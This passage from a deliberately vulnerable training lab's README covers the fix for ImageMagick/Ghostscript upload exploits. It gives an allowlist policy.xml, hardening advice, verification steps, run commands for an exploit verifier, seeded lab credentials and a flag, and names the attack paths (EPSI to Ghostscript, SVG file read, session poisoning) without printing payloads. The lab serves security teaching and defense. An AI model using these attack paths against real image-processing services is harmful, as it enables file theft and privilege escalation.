files, and upload metadata (`/tmp/frameflow_state/uploads.json`) all live under
that ephemeral filesystem, so a container restart or `make reset` starts clean.

> ⚠️ **Lab-only warning:** This logging intentionally records raw passwords,
> session cookies, uploaded payloads/metadata, ImageMagick command lines, and
> response bodies without redaction. Never reuse this logging configuration for
> real credentials or production customer data.

---

## 🛡️ How to Fix (The Secure Solution)

Switch `.env` to `MODE=secure` and reset the lab:

```bash
# Edit .env: MODE=secure
make reset LAB=upload-01
```

The secure mode keeps the pinned Ubuntu binaries so the comparison is honest:
ImageMagick 6.9.11-60 and Ghostscript 9.55.0 still run, but the
`/etc/ImageMagick-6/policy.xml` copied by `entrypoint.sh` is
`app/policies/policy-secure.xml`:

```xml
<policymap>
  <!-- No external delegates: this alone disables Ghostscript (gs) invocation. -->
  <policy domain="delegate" rights="none" pattern="*" />

  <!-- No image-processing filters / expression coders. -->
  <policy domain="filter" rights="none" pattern="*" />

  <!-- Deny every coder, then allow only the raster formats the app accepts. -->
  <policy domain="coder" rights="none" pattern="*" />
  <policy domain="coder" rights="read|write" pattern="{JPEG,PNG,GIF,WEBP}" />

  <!-- Mirror the coder allowlist at the module loader level. -->
  <policy domain="module" rights="none" pattern="*" />
  <policy domain="module" rights="read|write" pattern="{JPEG,PNG,GIF,WEBP}" />

  <!-- Keep ImageMagick's @file indirection disabled. -->
  <policy domain="path" rights="none" pattern="@*" />

  <!-- Tight resource limits for untrusted uploads. -->
  <policy domain="resource" name="memory" value="256MiB" />
  <policy domain="resource" name="map" value="512MiB" />
  <policy domain="resource" name="disk" value="256MiB" />
  <policy domain="resource" name="area" value="64MP" />
  <policy domain="resource" name="width" value="8KP" />
  <policy domain="resource" name="height" value="8KP" />
  <policy domain="resource" name="time" value="30" />
</policymap>
```

Why this works against all three exercises:

- **All delegates are denied.** ImageMagick cannot invoke `gs`, which cuts off
  the `EPSI`/`EPSF`/`EPI` path to PostScript execution. It also removes URL
  fetch delegates and any external filter helper.
- **Coder and module allowlist.** `SVG`, `MSVG`, `TEXT`, `LABEL`, `MSL`, `MVG`
  and all PostScript coders are not in `{JPEG,PNG,GIF,WEBP}`. The top-level
  upload is rejected at the coder-policy check (`SVG`) and the inner pseudo
  coders can never be reached. Access is checked for both reading uploads and
  writing previews.
- **No `@file` indirection.** `path @*` stays disabled, preventing
  `@file` list injection from upload content.
- **Bounded resources.** Memory, map, disk, area, width/height, and time
  limits reduce denial-of-service and parser-exhaustion exposure from huge or
  malformed images.
- **Normal raster uploads still work.** JPEG, PNG, GIF, and WebP preview
  generation uses only the allowed coders; `exploit.py` confirms a valid JPEG
  still produces a 519-byte PNG preview in secure mode.

Additional application-level and deployment defenses (defense in depth, beyond
what the single container demonstrates):

1. **Validate decoded content, not the extension.** Use a robust image parser
   to confirm the file decodes as a raster format, and reject polyglot or
   ambiguous inputs. Re-encode uploads into a clean format rather than asking a
   general-purpose converter to interpret the original.
2. **Do not share writable `/tmp` with other state.** Mount a private tmpfs
   per service, run image conversion in a separate sandboxed worker/container
   with a read-only root filesystem, and keep sessions outside any directory
   writable by the image processor.
3. **Harden server-side sessions.** Store session data in a database or a
   dedicated directory inaccessible to other processes; load identity and role
   from authoritative server-side records; use signed or encrypted session
   cookies where needed; never trust a role field from shared writable storage.
4. **Patch the imaging stack.** Keep ImageMagick and Ghostscript on vendor
   security updates. For this package line, the fixed upstream releases
   covering later coder/delegate policy bypasses are ImageMagick **6.9.13-61**
   and **7.1.2-36** or newer, and Ghostscript should be at least the current
   vendor security release. An allowlist policy is still required even on
   updated versions.
5. **Run the web tier unprivileged and observe.** The lab already drops
   privileges to `frameflow` via `setpriv` and logs every `convert` invocation,
   which is how you would detect unexpected delegates, long runtimes, and
   writes to unexpected paths. Note that privilege dropping alone does not
   contain an exploit that writes to the same account's allowed temp dirs.

### What to verify after the fix

With `MODE=secure` and fresh state, run the verifier with
`--expected-mode secure` and confirm:

- All three exploit payloads return `status: "failed"` with an ImageMagick
  `attempt to perform an operation not allowed by the security policy` error.
- The EPSI wrapper and session-poison payload never invoke Ghostscript; no
  `/tmp/frameflow-proof-*.txt` exists and no session file is overwritten.
- `/admin` still returns **HTTP 403** for Maya's member session and contains no
  `FLAG{...}`.
- The normal JPEG sanity upload still returns `status: "ready"` and a valid
  PNG preview, proving the allowlist did not break legitimate raster uploads.
- `/healthz` reports `mode: "secure"` and a different `policy_sha256` from the
  vulnerable Ubuntu default (`4e3725373fd79c67026f656adff2032e66631c18f4ca6de4fffd4745f3f4b4b1`).

---

## 🧪 Lab Operations Cheat Sheet

All commands run from the repository root with `.env` present (copy
`.env.example` if needed).

```bash
# Start the lab (vulnerable or secure per MODE in .env)
make up LAB=upload-01

# Rebuild and clear the ephemeral /tmp workspace and cookie state
make reset LAB=upload-01

# Stop the lab
make down LAB=upload-01

# Follow structured JSON logs
make logs LAB=upload-01

# Automated exploit verifier (uses --exercise all against the configured mode)
make test LAB=upload-01

# Explicit mode assertion in vulnerable mode
python labs/09-file-upload/upload-01-imagetragick2/exploit.py \
  --url http://127.0.0.1:8081 --expected-mode vulnerable

# Explicit mode assertion in secure mode
python labs/09-file-upload/upload-01-imagetragick2/exploit.py \
  --url http://127.0.0.1:8081 --expected-mode secure
```

| Service | Role | Published host port |
|---|---|---|
| `upload01-app` | Flask + Gunicorn web app; ImageMagick preview pipeline; file-backed sessions; single container | `${HOST_BIND_IP}:${PORT}` → `5000` |

- Seeded accounts: Maya Chen (`maya.chen@frameflow.test` / `gallery123`,
  member) and Elena Rossi (`elena.rossi@frameflow.test`, admin — not
  loginable; the admin role is reachable only through a poisoned session in
  this lab).
- Seeded private token: `/srv/frameflow/private/launch-token.txt` =
  `FLAG{1m4g3m4g1ck_svg_text_r34d}` (owned by `root:frameflow`, mode `640`).
- Runtime workspace: `/tmp/frameflow_uploads`, `/tmp/frameflow_previews`,
  `/tmp/frameflow_sessions`, `/tmp/frameflow_state` (all owned by `frameflow`
  and reset on container start).
- Session cookie: `frameflow_sid`, 32 lowercase hex chars, `HttpOnly`,
  `SameSite=Lax`, valid 12 hours.
- Health check: `GET /healthz` on the app; Docker healthcheck uses Python's
  `urllib.request` inside the container.

### Files of interest

| Path | Purpose |
|---|---|
| `app/server.py` | Routes, login, upload API, preview authorization, `/admin` role check |
| `app/imaging.py` | Builds and runs the `convert` command; logs command/stdout/stderr |
| `app/uploads.py` | Extension-only validation, predictable storage, metadata records |
| `app/sessions.py` | File-backed session interface (`/tmp/frameflow_sessions/sess_<sid>`) |
| `app/config.py` | Flags, credentials, paths, cookie settings, upload limits |
| `app/entrypoint.sh` | Selects policy by `MODE`, prepares `/tmp`, drops to `frameflow` with `setpriv`, starts Gunicorn |
| `app/policies/policy-secure.xml` | Strict allowlist policy used in `MODE=secure` |
| `app/Dockerfile` | Pinned Ubuntu 22.04 ImageMagick 6.9.11-60 + Ghostscript 9.55.0 runtime |
| `exploit.py` | Automated verifier for `read`, `write`, `escalate` (and secure-mode denial) |
